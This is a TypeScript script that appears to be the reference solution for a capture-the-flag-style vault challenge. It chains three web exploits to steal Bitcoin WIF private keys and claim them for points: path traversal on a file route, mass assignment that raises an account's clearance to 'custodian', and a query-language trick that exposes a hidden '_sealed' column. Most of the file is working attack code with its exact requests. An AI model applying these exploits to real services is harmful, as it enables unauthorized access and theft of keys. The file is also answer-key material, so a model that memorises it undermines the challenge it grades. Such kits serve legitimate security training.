// Tendrelo vault: recover the tier 1, 2 and 3 keys and claim them.
//
// One request per weakness, then one claim per key: seven requests in all, no
// discovery call, nothing derived from the clock or a random source.
//
//   1. GET  /v1/files?name=public/../keys/tier-01.wif   path traversal
//   2. POST /v1/claim                                   tier 1
//   3. POST /v1/account {display_name, clearance}       mass assignment
//   4. GET  /v1/custody/sealed                          tier 2
//   5. POST /v1/claim                                   tier 2
//   6. POST /v1/query {find ... show name,_sealed}      unchecked column
//   7. POST /v1/claim                                   tier 3

import { readFileSync } from "node:fs";

const origin = (process.env.MAKEFUN_ENV_URL ?? "http://127.0.0.1:8080").replace(/\/+$/, "");

// The brief is the entry's one input file. The API it documents is the whole of
// what this kit needs, so its text is read and not parsed.
const briefPath = process.env.MAKEFUN_PROMPT_FILE;
if (briefPath !== undefined && briefPath !== "") readFileSync(briefPath, "utf8");

type Reply = { status: number; json: Record<string, unknown> };

async function call(method: "GET" | "POST", target: string, body?: string): Promise<Reply> {
  const res = await fetch(origin + target, body === undefined ? { method } : { method, body });
  const text = await res.text();
  let json: unknown;
  try {
    json = JSON.parse(text);
  } catch {
    throw new Error(`${method} ${target} answered no JSON: ${text.slice(0, 160)}`);
  }
  if (json === null || typeof json !== "object" || Array.isArray(json)) {
    throw new Error(`${method} ${target} answered no JSON object`);
  }
  return { status: res.status, json: json as Record<string, unknown> };
}

function field(reply: Reply, key: string): unknown {
  if (reply.status !== 200) {
    const why = typeof reply.json.error === "string" ? reply.json.error : "no reason";
    throw new Error(`HTTP ${reply.status}: ${why}`);
  }
  return reply.json[key];
}

// A compressed mainnet WIF: 0x80 || 32 bytes || 0x01, base58check, so 51 or 52
// characters starting with K or L.
const WIF = /^[KL][1-9A-HJ-NP-Za-km-z]{50,51}$/;

function wifOf(value: unknown, where: string): string {
  const text = typeof value === "string" ? value.trim() : "";
  if (!WIF.test(text)) throw new Error(`${where} holds no WIF`);
  return text;
}

// --- tier 1: the file route checks the name before it normalises the path ---

async function tierOne(): Promise<string> {
  const reply = await call("GET", "/v1/files?name=public/../keys/tier-01.wif");
  return wifOf(field(reply, "text"), "the tier-01 file");
}

// --- tier 2: the account route copies every unlisted key into the account ---

async function tierTwo(): Promise<string> {
  const body = JSON.stringify({ display_name: "a", clearance: "custodian" });
  field(await call("POST", "/v1/account", body), "account");
  const sealed = field(await call("GET", "/v1/custody/sealed"), "sealed");
  if (sealed === null || typeof sealed !== "object") throw new Error("the custody file is no object");
  return wifOf((sealed as Record<string, unknown>).wif, "the custody file");
}

// --- tier 3: only the first shown column is checked against the visible list ---

async function tierThree(): Promise<string> {
  // No space after the closing quote: tokenize() ends a text literal at its
  // closing quote and skips whitespace, so the next word starts either way.
  const q = 'find accounts where plan="custody"show name,_sealed';
  const rows = field(await call("POST", "/v1/query", JSON.stringify({ q })), "rows");
  if (!Array.isArray(rows) || rows.length === 0) throw new Error("the query matched no row");
  const row = rows[0] as Record<string, unknown>;
  return wifOf(row._sealed, "the treasury-desk row");
}

// --- the claim ---

async function claim(tier: number, wif: string): Promise<void> {
  const body = JSON.stringify({ tier, key: wif });
  const reply = await call("POST", "/v1/claim", body);
  const answer = field(reply, "correct");
  if (answer !== true) throw new Error(`the vault refused the tier ${tier} key`);
  console.log(`tier ${tier}: claimed`);
}

// --- the run: recover, claim, and keep going past a tier that does not answer ---

const steps: Array<[number, () => Promise<string>]> = [
  [1, tierOne],
  [2, tierTwo],
  [3, tierThree],
];

let claimed = 0;
for (const [tier, recover] of steps) {
  try {
    await claim(tier, await recover());
    claimed += 1;
  } catch (err) {
    // A tier that fails costs its own points and nothing more: the vault has
    // already scored any key claimed before it, so the run goes on.
    console.error(`tier ${tier}: ${err instanceof Error ? err.message : String(err)}`);
  }
}

console.log(`${claimed} of 3 keys claimed`);
// The trial reads the vault's state, not this exit code, so the kit exits 0
// even when a tier fails: a nonzero exit would throw the whole run away.
process.exitCode = 0;
